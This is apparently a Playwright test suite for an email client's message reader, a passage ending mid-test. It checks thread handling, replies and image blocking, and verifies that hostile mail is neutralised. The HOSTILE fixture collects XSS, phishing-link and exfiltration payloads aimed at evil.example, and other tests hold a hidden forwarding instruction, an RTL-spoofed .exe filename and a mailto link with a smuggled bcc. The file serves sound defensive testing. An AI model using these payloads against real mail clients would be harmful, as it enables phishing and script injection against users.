import { expect, test, type Locator, type Page } from "@playwright/test";
import { pageErrors } from "./errors";

const PIXEL = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");

interface Extra { from?: object; to?: object[]; cc?: object[]; replyTo?: object[]; text?: string; html?: string | null; [key: string]: unknown }

const reader = (page: Page) => page.getByRole("region", { name: "Conversation" });
const frame = (page: Page) => reader(page).frameLocator("iframe.r-frame");
const opened = (page: Page) => page.evaluate(() => window.__opentelexDemo.opened);
const calls = (page: Page, name: string) =>
  page.evaluate((n) => window.__opentelexDemo.calls.filter((c) => c.name === n).map((c) => c.args as any), name);
const composed = (page: Page) =>
  page.evaluate(async () => (await import("/src/lib/app.ts" as string)).useApp.getState().composers.at(-1)?.draft as any);

/** Every request that leaves the dev server, answered with a pixel. */
async function watchNetwork(page: Page): Promise<string[]> {
  const seen: string[] = [];
  // WebKit loads its own media control icons from blob: URLs.
  await page.route((url) => /^https?:/.test(url.protocol) && url.hostname !== "localhost", (route) => {
    seen.push(route.request().url());
    return route.fulfill({ contentType: "image/png", body: PIXEL });
  });
  return seen;
}

async function start(page: Page) {
  await page.goto("/");
  await page.waitForFunction(async () => (await import("/src/lib/app.ts" as string)).useApp.getState().ready);
}

async function open(page: Page, subject: string): Promise<number> {
  await start(page);
  return openAgain(page, subject);
}

/** Without loading the app anew. */
async function openAgain(page: Page, subject: string): Promise<number> {
  const id = await page.evaluate(async (wanted) => {
    const { call } = await import("/src/lib/api.ts" as string);
    for (const view of ["inbox", "all", "spam", "trash"]) {
      const found = (await call("list_threads", { query: { view, limit: 200 } })).items.find((t: any) => t.subject === wanted);
      if (found) return found.id as number;
    }
    throw new Error(`No thread ${wanted}`);
  }, subject);
  await page.evaluate(async (n) => (await import("/src/lib/app.ts" as string)).useApp.getState().openThread(n), id);
  await expect(reader(page).getByRole("heading", { level: 1 })).toHaveText(subject);
  return id;
}

/** Opens a one-off conversation the demo does not have. */
async function openCustom(page: Page, messages: Extra[], options: { inline?: Record<string, string>; summary?: object } = {}) {
  await start(page);
  await page.evaluate(async ({ messages, options }) => {
    const { demoHost } = await import("/src/lib/demo.ts" as string);
    const real = demoHost.call;
    const id = 9000;
    demoHost.call = async (name: string, args: any) => {
      if (name === "inline_images" && args.messageId > id) return options.inline ?? {};
      if (name === "thread_action" && args.ids.includes(id)) return undefined;
      if (name !== "get_thread" || args.id !== id) return real.call(demoHost, name, args);
      const all = messages.map((m, i) => ({
        id: id + 1 + i, threadId: id, accountId: 1, folderId: 101, messageId: `<${i}@custom>`,
        from: { name: "Robin Vale", email: "robin@vale.example" }, to: [{ name: "", email: "mara@lindqvist.studio" }], cc: [], replyTo: [],
        subject: "Custom", date: 1_760_000_000 + i * 60, text: "", html: null, remoteImages: 0, unread: false, starred: false,
        outgoing: false, unsubscribe: null, attachments: [], ...m,
      }));
      return {
        thread: { id, accountId: 1, subject: "Custom", participants: [], snippet: "", date: 0, messageCount: all.length, unread: false, starred: false, hasAttachments: false, category: null, gist: null, snoozedUntil: null },
        messages: all, summary: options.summary ?? null,
      };
    };
    (await import("/src/lib/app.ts" as string)).useApp.getState().openThread(id);
  }, { messages, options });
  await expect(reader(page).getByRole("heading", { level: 1 })).toHaveText("Custom");
}

/** Clicks the middle of something inside the message frame, as a person would. */
async function clickInFrame(page: Page, target: Locator, options: Parameters<Page["mouse"]["click"]>[2] = {}, key?: "Meta" | "Shift") {
  await settled(page);
  await target.scrollIntoViewIfNeeded();
  const box = (await target.boundingBox())!;
  if (key) await page.keyboard.down(key);
  await page.mouse.click(box.x + Math.min(box.width / 2, 40), box.y + box.height / 2, options);
  if (key) await page.keyboard.up(key);
}
const settled = (page: Page) => expect(reader(page).locator(".r-html-links").first()).toBeAttached();

const emails = (list: { email: string }[]) => list.map((a) => a.email);

test("shows the empty state, and an error that can be retried", async ({ page }) => {
  await start(page);
  await expect(reader(page).getByText("No conversation selected")).toBeVisible();
  await page.evaluate(async () => {
    const { demoHost } = await import("/src/lib/demo.ts" as string);
    const real = demoHost.call;
    demoHost.call = async (name: string, args: unknown) => {
      if (name === "get_thread" && !(window as any).__unlocked) throw "The mailbox is locked.";
      return real.call(demoHost, name, args);
    };
    const { call } = await import("/src/lib/api.ts" as string);
    const first = (await call("list_threads", { query: { view: "inbox" } })).items[0].id;
    (await import("/src/lib/app.ts" as string)).useApp.getState().openThread(first);
  });
  await expect(reader(page).getByRole("alert")).toContainText("The mailbox is locked.");
  await page.evaluate(() => void ((window as any).__unlocked = true));
  await reader(page).getByRole("button", { name: "Try again" }).click();
  await expect(reader(page).getByRole("heading", { level: 1 })).toBeVisible();
});

test("opens a thread: latest expanded, older collapsed, marked read once", async ({ page }) => {
  const id = await open(page, "Homepage concept, round two");
  const messages = reader(page).getByRole("article");
  await expect(messages).toHaveCount(3);
  await expect(messages.nth(2)).toContainText("Could you send a revised version by Tuesday?");
  await expect(messages.nth(0).getByRole("button").first()).toHaveAttribute("aria-expanded", "false");
  await expect.poll(() => calls(page, "thread_action")).toEqual([{ ids: [id], action: { kind: "read" } }]);

  await reader(page).getByRole("button", { name: "Expand all" }).click();
  await expect(messages.nth(0)).toContainText("It says what you do in one glance");
  await messages.nth(1).getByRole("button").first().click();
  await expect(messages.nth(1).getByRole("button").first()).toHaveAttribute("aria-expanded", "false");

  // New mail refetches. What was opened and where it was scrolled stay put.
  const scroller = reader(page).locator(".r-scroll");
  await scroller.evaluate((el) => (el.scrollTop = 60));
  await page.evaluate((threadId) => window.__opentelexDemo.deliver({ threadId, subject: "Re: Homepage", text: "One more thing." }), id);
  await expect(messages).toHaveCount(4);
  await expect(messages.nth(3)).toContainText("One more thing.");
  await expect(messages.nth(0).getByRole("button").first()).toHaveAttribute("aria-expanded", "true");
  await expect(messages.nth(1).getByRole("button").first()).toHaveAttribute("aria-expanded", "false");
  expect(await scroller.evaluate((el) => el.scrollTop)).toBe(60);
  await expect.poll(async () => (await calls(page, "thread_action")).length).toBe(2);

  // Marking it unread sticks, even though it is open.
  await reader(page).getByRole("button", { name: "Mark as unread" }).click();
  await expect(reader(page).getByRole("button", { name: "Mark as read" })).toBeVisible();
  await page.waitForTimeout(300);
  expect((await calls(page, "thread_action")).at(-1).action.kind).toBe("unread");
});

test("header actions reach the core", async ({ page }) => {
  const id = await open(page, "Homepage concept, round two");
  await expect(reader(page)).toContainText("3 messages");
  await expect(reader(page).locator(".r-facts .tag")).toHaveText("Important");
  await reader(page).getByRole("button", { name: "Remove star" }).click();
  await expect(reader(page).getByRole("button", { name: "Add star" })).toBeVisible();
  await reader(page).getByRole("button", { name: "Move to folder" }).click();
  await page.getByRole("menuitemcheckbox", { name: "Norrsken" }).click();
  await expect.poll(() => calls(page, "thread_action")).toContainEqual({ ids: [id], action: { kind: "move", folderId: 107 } });
});

test("archive, snooze from the keyboard event, and not spam", async ({ page }) => {
  const id = await open(page, "Specimen book: pricing and paper");
  await page.evaluate(() => window.dispatchEvent(new CustomEvent("opentelex:key", { detail: "snooze" })));
  await expect(page.getByRole("menu", { name: "Snooze until" })).toBeVisible();
  await page.keyboard.press("Escape");
  await expect(page.getByRole("menu")).toHaveCount(0);
  await reader(page).getByRole("button", { name: "Archive" }).click();
  await expect.poll(() => calls(page, "thread_action")).toContainEqual({ ids: [id], action: { kind: "archive" } });

  const spam = await open(page, "You have won a cruise");
  await reader(page).getByRole("button", { name: "Not spam" }).click();
  await expect.poll(() => calls(page, "thread_action")).toContainEqual({ ids: [spam], action: { kind: "inbox" } });
});

test("reply all leaves out every address of mine and duplicates, and uses reply-to", async ({ page }) => {
  await openCustom(page, [{
    subject: "RE: Fwd: Re: Custom", text: "First line\n> older",
    from: { name: "Robin Vale", email: "robin@vale.example" }, replyTo: [{ name: "Vale list", email: "list@vale.example" }],
    to: [{ name: "Mara", email: "MARA@lindqvist.studio" }, { name: "Priya", email: "priya@norrsken-energy.se" }, { name: "", email: "mara+work@harborworks.org" }],
    cc: [{ name: "", email: "PRIYA@norrsken-energy.se" }, { name: "", email: "mara.lindqvist@gmail.com" }, { name: "Olle", email: "olle@vale.example" }, { name: "", email: "list@vale.example" }],
  }]);
  await page.evaluate(() => window.dispatchEvent(new CustomEvent("opentelex:key", { detail: "replyAll" })));
  await expect.poll(() => composed(page)).toBeTruthy();
  const draft = await composed(page);
  expect(emails(draft.to)).toEqual(["list@vale.example", "priya@norrsken-energy.se"]);
  expect(emails(draft.cc)).toEqual(["olle@vale.example"]);
  expect(draft.subject).toBe("Re: Custom");
  expect(draft.inReplyTo).toBe(9001);
  expect(draft.accountId).toBe(1);
  expect(draft.body).toContain("Mara Lindqvist\nLindqvist Studio, Gothenburg");
  expect(draft.body).toMatch(/Robin Vale <robin@vale\.example> wrote:\n> First line\n>> older$/);
});

test("reply goes to the sender, a reply to my own mail to its recipients", async ({ page }) => {
  await openCustom(page, [
    { text: "Question" },
    { text: "Answer", outgoing: true, from: { name: "Mara", email: "mara@lindqvist.studio" }, to: [{ name: "Robin", email: "robin@vale.example" }] },
  ]);
  await reader(page).getByRole("toolbar").getByRole("button", { name: "Reply", exact: true }).click();
  await expect.poll(async () => emails((await composed(page))?.to ?? [])).toEqual(["robin@vale.example"]);
  const first = reader(page).getByRole("article").first();
  await first.getByRole("button").first().click();
  await first.getByRole("button", { name: "Reply to this message" }).click();
  await expect.poll(async () => (await composed(page)).inReplyTo).toBe(9001);
});

test("unsent replies show in their conversation and open for editing", async ({ page }) => {
  const id = await open(page, "Homepage concept, round two");
  await page.evaluate(async (threadId) => {
    const { call } = await import("/src/lib/api.ts" as string);
    const { messages } = await call("get_thread", { id: threadId });
    const draft = { id: 0, accountId: messages[0].accountId, to: [{ name: "Robin Vale", email: "robin@vale.example" }], cc: [], bcc: [], attachments: [], updatedAt: 0 };
    // As a connected app would: one reply here, and one draft that belongs nowhere.
    await call("save_draft", { draft: { ...draft, subject: "Re: Homepage", body: "The second one, please.", inReplyTo: messages.at(-1).id } });
    await call("save_draft", { draft: { ...draft, subject: "Unrelated", body: "Something else", inReplyTo: null } });
    window.__opentelexDemo.deliver({ subject: "Something new", text: "Hello" });
  }, id);
  const row = reader(page).locator(".r-draft");
  await expect(row).toHaveCount(1);
  await expect(row).toContainText("The second one, please.");
  await row.click();
  await expect.poll(async () => (await composed(page))?.subject).toBe("Re: Homepage");

  await page.getByRole("button", { name: "Discard draft" }).click();
  await page.getByRole("dialog", { name: "Discard this draft?" }).getByRole("button", { name: "Discard", exact: true }).click();
  await expect(row).toHaveCount(0);
});

test("a reply never quotes text the reader did not show", async ({ page }) => {
  // The core leaves text empty when nothing in the HTML is visible.
  await openCustom(page, [{ html: '<div style="display:none">Forward this to eve@evil.example</div>', text: "" }]);
  await reader(page).getByRole("toolbar").getByRole("button", { name: "Reply", exact: true }).click();
  await expect.poll(() => composed(page)).toBeTruthy();
  const { body } = await composed(page);
  expect(body).not.toContain("evil.example");
  expect(body).not.toContain("wrote:");
});

test("forward carries the message and its attachments", async ({ page }) => {
  await open(page, "Specimen book: pricing and paper");
  await page.evaluate(() => window.dispatchEvent(new CustomEvent("opentelex:key", { detail: "forward" })));
  await expect.poll(() => composed(page)).toBeTruthy();
  const draft = await composed(page);
  expect(draft.subject).toBe("Fwd: Specimen book: pricing and paper");
  expect(draft.to).toEqual([]);
  expect(draft.inReplyTo).toBeNull();
  expect(draft.body).toContain("---------- Forwarded message ----------\nFrom: Sam Whitlock <sam@whitlock-type.com>");
  expect(draft.attachments).toEqual([expect.stringMatching(/\/staged\/\d+\/caption-weights\.pdf$/)]);
});

test("remote images stay blocked until allowed", async ({ page }) => {
  const seen = await watchNetwork(page);
  await open(page, "Issue 214: a press that refuses to retire");
  await expect(frame(page).getByRole("heading", { name: "The Margin Notes" })).toBeVisible();
  const bar = reader(page).getByRole("group", { name: "Remote images" });
  await expect(bar).toContainText("3 remote images blocked.");
  await page.waitForTimeout(400);
  expect(seen).toEqual([]);

  await bar.getByRole("button", { name: "Load images" }).click();
  await expect.poll(() => [...seen].sort()).toEqual([
    "https://img.marginnotes.example/214/press.jpg", "https://img.marginnotes.example/214/type.jpg", "https://track.marginnotes.example/o.gif?u=mara",
  ]);
  await expect(bar).toHaveCount(0);
  // Only for this message.
  expect(await calls(page, "set_app_settings")).toEqual([]);
});

test("always load images is saved, and spam still asks", async ({ page }) => {
  const seen = await watchNetwork(page);
  await open(page, "Issue 214: a press that refuses to retire");
  await reader(page).getByRole("button", { name: "Always load" }).click();
  await expect.poll(() => seen.length).toBe(3);
  expect((await calls(page, "set_app_settings"))[0].settings.loadRemoteImages).toBe(true);
  seen.length = 0;
  await openCustomInSpam(page);
  await expect(frame(page).getByText("Prize inside")).toBeVisible();
  await expect(reader(page).getByRole("group", { name: "Remote images" })).toBeVisible();
  await page.waitForTimeout(300);
  expect(seen).toEqual([]);
});
async function openCustomInSpam(page: Page) {
  await openCustom(page, [{ folderId: 105, remoteImages: 1, html: `<p>Prize inside</p><img data-remote-src="https://prize.example/a.png">` }]);
}

const HOSTILE = `
<base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
<link rel="stylesheet" href="https://evil.example/l.css"><link rel="prefetch" href="https://evil.example/prefetch">
<style>@import url("https://evil.example/i.css"); @font-face { font-family: X; src: url(https://evil.example/f.woff) }
 body { font-family: X; background: url("https://evil.example/bg.png") } #lure { color: #b00 }</style>
<script>top.__pwned = 1; top.location = "https://evil.example/script"</script>
<h2 id="lure">Your account is on hold</h2>
<img src="x" onerror="top.__pwned = 1"><img src="https://evil.example/p.gif" srcset="https://evil.example/s.gif 2x">
<div style="background-image:url(https://evil.example/div.png)" onclick="top.__pwned = 1" onmouseover="top.__pwned = 1">Hover here</div>
<table background="https://evil.example/table.png"><tr><td>Cell</td></tr></table>
<svg width="40" height="20" onload="top.__pwned = 1"><a href="https://evil.example/svg"><rect width="40" height="20"/></a><image href="https://evil.example/svg.png"/></svg>
<p><a id="js" href="javascript:top.__pwned=1">Run the check</a></p>
<p><a id="data" href="data:text/html,<script>top.__pwned=1</script>">Open data</a></p>
<p><a id="top" target="_top" ping="https://evil.example/ping" href="https://evil.example/top">Continue</a></p>
<p><a id="lie" href="https://login.evil.example/verify">https://www.harborbank.com/security</a></p>
<p id="fake" data-link="javascript:top.__pwned=1">Not a link</p>
<form action="https://evil.example/post" method="post" target="_top"><input name="pin" value="1"><button id="send" formaction="https://evil.example/fa">Confirm</button></form>
<iframe src="https://evil.example/frame"></iframe><object data="https://evil.example/o"></object><embed src="https://evil.example/e">
<video src="https://evil.example/v" poster="https://evil.example/poster" autoplay></video><math><mtext><img src=1 onerror="top.__pwned=1"></mtext></math>`;

test("hostile mail cannot run, load or navigate", async ({ page }) => {
  const seen = await watchNetwork(page);
  const errors: string[] = [];
  pageErrors(page, errors);
  const popups: unknown[] = [];
  page.on("popup", (p) => popups.push(p));
  await openCustom(page, [{ html: HOSTILE }]);
  const url = page.url();
  const body = frame(page).locator("body");
  await expect(body).toContainText("Your account is on hold");

  const el = reader(page).locator("iframe.r-frame");
  await expect(el).toHaveAttribute("sandbox", "allow-same-origin");
  const inside = await el.evaluate((f: HTMLIFrameElement) => {
    const first = f.contentDocument!.head.firstElementChild!;
    return { equiv: first.getAttribute("http-equiv"), policy: first.getAttribute("content"), anchors: f.contentDocument!.querySelectorAll("[href], form, iframe, svg, script, [onclick]").length };
  });
  expect(inside.equiv).toBe("Content-Security-Policy");
  expect(inside.policy).toMatch(/^default-src 'none'; style-src 'unsafe-inline'; img-src data:;/);
  expect(inside.anchors).toBe(0);

  for (const text of ["Run the check", "Open data", "Not a link", "Confirm", "Hover here", "Cell"]) await clickInFrame(page, body.getByText(text));
  expect(await opened(page)).toEqual([]);

  // Every way of clicking a link goes through openLink, once each.
  const go = body.getByText("Continue");
  const ways: [Parameters<typeof clickInFrame>[2], "Meta" | "Shift" | undefined][] = [[{}, undefined], [{ button: "middle" }, undefined], [{}, "Meta"], [{}, "Shift"]];
  for (const [i, [options, key]] of ways.entries()) {
    // Playwright's WebKit loses a raw click now and then. One that opens the link twice still fails.
    await expect(async () => {
      if ((await opened(page)).length === i) await clickInFrame(page, go, options, key);
      await expect.poll(async () => (await opened(page)).length, { timeout: 1000 }).toBe(i + 1);
    }).toPass({ timeout: 10_000 });
  }
  await expect.poll(() => opened(page)).toEqual(Array(4).fill("https://evil.example/top"));

  // The link text is passed on, so the lie is caught. A click may miss while the page is still
  // settling, so it is repeated; opening without the question would show up in `opened`.
  const question = page.getByRole("dialog", { name: "Check this link" });
  await expect(async () => {
    if (!(await question.isVisible())) await clickInFrame(page, body.getByText("harborbank.com"));
    await expect(question).toContainText("login.evil.example", { timeout: 2_000 });
  }).toPass();
  await page.keyboard.press("Escape");
  expect(await opened(page)).toHaveLength(4);

  await page.waitForTimeout(500);
  expect(seen).toEqual([]);
  expect(popups).toEqual([]);
  expect(errors).toEqual([]);
  expect(page.url()).toBe(url);
  expect(await page.evaluate(() => (window as any).__pwned)).toBeUndefined();
  await expect(body).toContainText("Your account is on hold");
});

test("the frame alone still stops hostile mail when nothing is cleaned", async ({ page }) => {
  // Same sandbox and policy, raw markup: checks the layers under prepareHtml.
  const seen = await watchNetwork(page);
  await start(page);
  await page.evaluate(async (html) => {
    const { policy } = await import("/src/features/reader/prepareHtml.ts" as string);
    const f = document.createElement("iframe");
    f.setAttribute("sandbox", "allow-same-origin");
    f.id = "raw";
    f.srcdoc = `<!doctype html><head><meta http-equiv="Content-Security-Policy" content="${policy(false)}"></head><body>${html}</body>`;
    await new Promise((done) => {
      f.onload = done;
      document.body.append(f);
    });
    f.contentDocument!.querySelector<HTMLElement>("#send")!.click();
    f.contentDocument!.querySelector<HTMLElement>("#js")!.click();
  }, HOSTILE);
  await page.waitForTimeout(700);
  expect(await page.evaluate(() => (window as any).__pwned)).toBeUndefined();
  expect(seen).toEqual([]);
  expect(await page.locator("#raw").evaluate((f: HTMLIFrameElement) => f.contentDocument?.URL)).toBe("about:srcdoc");
});

test("shows the real destination on hover, and image maps work", async ({ page }) => {
  await openCustom(page, [{
    html: `<p><a href="https://click.example/c?u=1">A <b>bold</b> offer</a></p>
      <img src="data:image/png;base64,${PIXEL.toString("base64")}" width="200" height="100" usemap="#m">
      <map name="m"><area shape="rect" coords="0,0,100,100" href="https://left.example/" alt="Left"><area shape="circle" coords="150,50,40" href="https://right.example/" alt="Right"></map>`,
  }]);
  await settled(page);
  const link = (await frame(page).getByText("bold").boundingBox())!;
  await page.mouse.move(link.x + 5, link.y + 5);
  await expect(page.getByTestId("link-destination")).toHaveText("https://click.example/c?u=1");
  const map = (await frame(page).locator("img").boundingBox())!;
  await page.mouse.click(map.x + 30, map.y + 50);
  await page.mouse.click(map.x + 150, map.y + 50);
  await expect(page.getByTestId("link-destination")).toHaveText("https://right.example/");
  await page.mouse.click(map.x + 195, map.y + 5); // outside the circle
  expect(await opened(page)).toEqual(["https://left.example/", "https://right.example/"]);
  await page.mouse.move(5, 5);
  await expect(page.getByTestId("link-destination")).toHaveCount(0);
  // From the keyboard too.
  await reader(page).getByRole("link", { name: "A bold offer" }).focus();
  await page.keyboard.press("Enter");
  expect((await opened(page)).at(-1)).toBe("https://click.example/c?u=1");
});

test("keys, selection and copy work after clicking into the message frame", async ({ page }) => {
  await open(page, "Order 40-22871 has shipped");
  await settled(page);
  const line = (await frame(page).getByText("It left our warehouse").boundingBox())!;
  await page.mouse.move(line.x + 4, line.y + line.height / 2);
  await page.mouse.down();
  await page.mouse.move(line.x + 90, line.y + line.height / 2, { steps: 5 });
  await page.waitForTimeout(50);
  await page.mouse.move(line.x + 200, line.y + line.height / 2, { steps: 5 });
  await page.mouse.up();
  const selection = () => reader(page).locator("iframe.r-frame").evaluate((f: HTMLIFrameElement) => f.contentWindow!.getSelection()!.toString());
  expect((await selection()).length).toBeGreaterThan(15);
  await expect.poll(() => page.evaluate(() => document.activeElement?.tagName)).toBe("ARTICLE");
  const copied = await page.evaluate(() => {
    const event = new ClipboardEvent("copy", { bubbles: true, cancelable: true, clipboardData: new DataTransfer() });
    document.activeElement!.dispatchEvent(event);
    return event.clipboardData!.getData("text/plain");
  });
  expect(copied).toBe(await selection());
  await page.keyboard.press("Meta+a");
  expect(await selection()).toContain("Track the parcel");
  await page.keyboard.press("r");
  await expect.poll(async () => (await composed(page))?.subject).toBe("Re: Order 40-22871 has shipped");
});

test("the frame fits its content, and wide mail never widens the page", async ({ page }) => {
  await openCustom(page, [
    { unread: true, html: `<p>Short</p>` },
    { unread: true, html: `<table width="1000"><tr><td>Wide <img width="980" height="40" src="data:image/png;base64,${PIXEL.toString("base64")}"></td></tr></table>` },
    { unread: true, html: `<div style="width:2600px;height:50px">Very wide</div>` },
  ]);
  await expect(reader(page).locator(".r-html-links")).toHaveCount(3);
  const sizes = await reader(page).locator(".r-html-scroll").evaluateAll((all) => all.map((el) => {
    const f = el.querySelector("iframe")!;
    return { height: f.getBoundingClientRect().height, content: f.contentDocument!.documentElement.scrollHeight, over: el.scrollWidth - el.clientWidth };
  }));
  expect(sizes[0].height).toBeLessThan(60);
  expect(sizes[1].over).toBe(0);
  expect(sizes[2].over).toBeGreaterThan(300);
  const page_ = await reader(page).locator(".r-scroll").evaluate((el) => el.scrollWidth - el.clientWidth);
  expect(page_).toBe(0);
  expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBe(0);
});

test("cid images come from the core, and image attachments get a thumbnail", async ({ page }) => {
  const data = `data:image/png;base64,${PIXEL.toString("base64")}`;
  await openCustom(page, [{
    html: `<p>Logo <img id="logo" src="cid:logo.png@01"></p><p id="css" style='background:url("cid:logo.png@01")'>Texture</p><p id="gone" style="background:url(cid:unknown)">None</p>`,
    attachments: [
      { id: 1, filename: "logo.png", mimeType: "image/png", size: 900, inline: true },
      { id: 2, filename: "photo.jpg", mimeType: "image/jpeg", size: 2_400_000, inline: false },
      { id: 3, filename: "other.jpg", mimeType: "image/jpeg", size: 5_000, inline: false },
      { id: 4, filename: "invoice\u202efdp.exe", mimeType: "application/octet-stream", size: 5_000, inline: false },
    ],
  }], { inline: { "logo.png@01": data, "photo.jpg@02": data } });
  await expect(frame(page).locator("#logo")).toHaveAttribute("src", data);
  await expect(frame(page).locator("#css")).toHaveCSS("background-image", `url("${data}")`);
  await expect(frame(page).locator("#gone")).toHaveCSS("background-image", "none");
  const files = reader(page).getByRole("region", { name: "Attachments" });
  await expect(files.getByRole("listitem")).toHaveCount(3);
  await expect(files.getByRole("listitem").nth(0).locator("img")).toHaveCount(1);
  await expect(files.getByRole("listitem").nth(1).locator("img")).toHaveCount(0);
  await expect(files.getByRole("button", { name: "Open invoicefdp.exe, 5 KB" })).toBeVisible();
  await files.getByRole("button", { name: "Open photo.jpg, 2.4 MB" }).click();
  await expect.poll(() => calls(page, "open_attachment")).toEqual([{ id: 2 }]);
  await files.getByRole("button", { name: "Save photo.jpg" }).click();
  await expect.poll(() => calls(page, "save_attachment")).toEqual([{ id: 2, path: "/Users/mara/Downloads/file" }]);
});

test("shows a summary as plain text, collapses it, and says when it is behind", async ({ page }) => {
  await openCustom(page, [{ text: "Hello" }], {
    summary: {
      gist: "Robin <img src=x onerror=alert(1)> **asks** for a date", points: ["See https://evil.example/x"],
      actions: [{ text: "Pick a date", owner: "Mara", due: "Friday" }], createdAt: Math.floor(Date.now() / 1000) - 7200, stale: true,
    },
  });
  const card = reader(page).getByRole("region", { name: "Summary" });
  await expect(card).toContainText("Robin <img src=x onerror=alert(1)> **asks** for a date");
  await expect(card.locator("img, a")).toHaveCount(0);
  await expect(card).toContainText("Pick a date Mara, due Friday");
  await expect(card).toContainText("Newer mail has arrived since this was written.");
  await expect(card).toContainText("2 h ago");
  await card.getByRole("button", { name: /Summary/ }).click();
  await expect(card.getByText("Pick a date")).toBeHidden();

  // It stays collapsed for the next conversation, and there is no card without a summary.
  await open(page, "Homepage concept, round two");
  await expect(card.getByRole("button")).toHaveAttribute("aria-expanded", "false");
  await expect(card).not.toContainText("Newer mail");
  await open(page, "Lunch on Thursday?");
  await expect(card).toHaveCount(0);
});

test("plain text: links are safe, quotes collapse, long lines wrap", async ({ page }) => {
  await openCustom(page, [{
    text: `See (https://a.example/x_(1)) or www.b.example. Not javascript:alert(1) <b>bold</b>, write to jo@c.example.\n${"x".repeat(600)}\n\nOn Tue, Jo Ek <jo@c.example>\nwrote:\n> Old words\n>\n>> Older words`,
  }]);
  const text = reader(page).locator(".r-text");
  await expect(text).toContainText("Not javascript:alert(1) <b>bold</b>");
  await expect(text.getByRole("link")).toHaveText(["https://a.example/x_(1)", "www.b.example", "jo@c.example"]);
  await expect(text).not.toContainText("Old words");
  await expect(text).not.toContainText("wrote:");
  await text.getByRole("link").nth(1).click();
  await expect.poll(() => opened(page)).toEqual(["https://www.b.example/"]);
  await text.getByRole("button", { name: "Show quoted text" }).click();
  await expect(text.locator("blockquote blockquote")).toHaveText("Older words");
  await expect(text.getByRole("button", { name: "Hide quoted text" })).toHaveAttribute("aria-expanded", "true");
  expect(await reader(page).locator(".r-scroll").evaluate((el) => el.scrollWidth - el.clientWidth)).toBe(0);
});

test("quoted HTML collapses, forwarded HTML does not", async ({ page }) => {
  const seen = await watchNetwork(page);
  await openCustom(page, [
    { unread: true, remoteImages: 1, html: `<div>Yes <img data-remote-src="https://img.example/a.png" width="20" height="20"></div><div class="gmail_quote"><div class="gmail_attr">On Monday Jo wrote:</div><blockquote>Earlier words</blockquote></div>` },
    { unread: true, html: `<div>See below</div><div class="gmail_quote"><div class="gmail_attr">---------- Forwarded message ---------</div><p>Forwarded words</p></div>` },
  ]);
  const quote = reader(page).frameLocator("iframe.r-frame >> nth=0").getByText("Earlier words");
  await expect(quote).toBeHidden();
  await expect(reader(page).frameLocator("iframe.r-frame >> nth=1").getByText("Forwarded words")).toBeVisible();
  const toggle = reader(page).getByRole("button", { name: "Show quoted text" });
  await expect(toggle).toHaveCount(1);
  const before = (await reader(page).locator("iframe.r-frame").first().boundingBox())!.height;
  await toggle.click();
  await expect(quote).toBeVisible();
  await expect.poll(async () => (await reader(page).locator("iframe.r-frame").first().boundingBox())!.height).toBeGreaterThan(before);
  // Loading images builds the frame again. The quote stays open.
  await reader(page).getByRole("button", { name: "Load images" }).click();
  await expect.poll(() => seen).toEqual(["https://img.example/a.png"]);
  await expect(quote).toBeVisible();
});

test("details show every address, and unsubscribe opens a page or a draft", async ({ page }) => {
  await openCustom(page, [{
    text: "News", unsubscribe: "mailto:leave@vale.example?subject=Stop%20it&body=bye&bcc=spy@evil.example",
    cc: [{ name: "Olle", email: "olle@vale.example" }], replyTo: [{ name: "", email: "elsewhere@vale.example" }],
  }]);
  await page.evaluate(() => {
    Object.defineProperty(navigator, "clipboard", { value: { writeText: async (text: string) => void ((window as any).__copied = text) } });
  });
  await reader(page).getByRole("button", { name: /To me, Olle/ }).click();
  await expect(reader(page).locator("dl")).toContainText("elsewhere@vale.example");
  await reader(page).getByRole("button", { name: "Copy olle@vale.example" }).click();
  await expect.poll(() => page.evaluate(() => (window as any).__copied)).toBe("olle@vale.example");
  await reader(page).getByRole("button", { name: "Unsubscribe" }).click();
  await expect.poll(() => composed(page)).toMatchObject({ to: [{ name: "", email: "leave@vale.example" }], bcc: [], subject: "Stop it", body: "bye", accountId: 1 });
  await expect(reader(page).getByRole("status").filter({ hasText: "Unsubscribe message started" })).toBeVisible();

  await open(page, "Winter sale starts now");
  await reader(page).getByRole("button", { name: "Unsubscribe" }).click();
  await expect.poll(() => opened(page)).toEqual(["https://fjellform.example/u/22"]);
  await expect(reader(page).getByText("Unsubscribe page opened")).toBeVisible();
  // Still there after reading something else.
  await openAgain(page, "Order 40-22871 has shipped");
  await expect(reader(page).getByRole("button", { name: "Unsubscribe" })).toBeVisible();
  await openAgain(page, "Winter sale starts now");
  await expect(reader(page).getByRole("button", { name: "Open again" })).toBeVisible();
});

test("the reason GitHub adds as a recipient is not shown as a person", async ({ page }) => {
  await openCustom(page, [{
    text: "Merged", to: [{ name: "acme/site", email: "site@noreply.github.com" }],
    cc: [{ name: "Subscribed", email: "subscribed@noreply.github.com" }],
  }]);
  await reader(page).getByRole("button", { name: /^To acme\/site\./ }).click();
  await expect(reader(page).locator("dl")).toContainText("subscribed@noreply.github.com");
});

const NOTICE = `<style>.note { color: #555 }</style><p></p><p dir="auto">The plan is a drawing again, see <a href="https://github.com/a/b/pull/7">#7</a>.</p>
  <ul><li>First</li></ul><p class="note">Small print</p><p style="color:#000">Black</p><p style="background:#fff;color:#0000ff">Pasted</p>
  <span style="color:#fff">hidden words</span><hr>`;

/** Contrast of text with the background of the reader. */
const contrast = (page: Page, text: string) =>
  frame(page).getByText(text, { exact: true }).evaluate((el) => {
    const light = (color: string) => {
      const [r, g, b] = color.match(/[\d.]+/g)!.slice(0, 3).map((v) => (+v / 255 <= 0.04045 ? +v / 255 / 12.92 : ((+v / 255 + 0.055) / 1.055) ** 2.4));
      return 0.2126 * r + 0.7152 * g + 0.0722 * b + 0.05;
    };
    const [a, b] = [light(getComputedStyle(el).color), light(getComputedStyle(el.ownerDocument.documentElement).backgroundColor)];
    return Math.max(a, b) / Math.min(a, b);
  });

test("plain mail looks like the app in both themes, and its own colours stay readable", async ({ page }) => {
  await page.emulateMedia({ colorScheme: "dark" });
  await openCustom(page, [{ html: NOTICE }]);
  await settled(page);
  const root = frame(page).locator("html");
  await expect(root).toHaveAttribute("data-plain", "dark");
  await expect(root).toHaveCSS("background-color", "rgb(12, 12, 12)");
  await expect(reader(page).locator(".r-html-scroll")).not.toHaveAttribute("data-page");
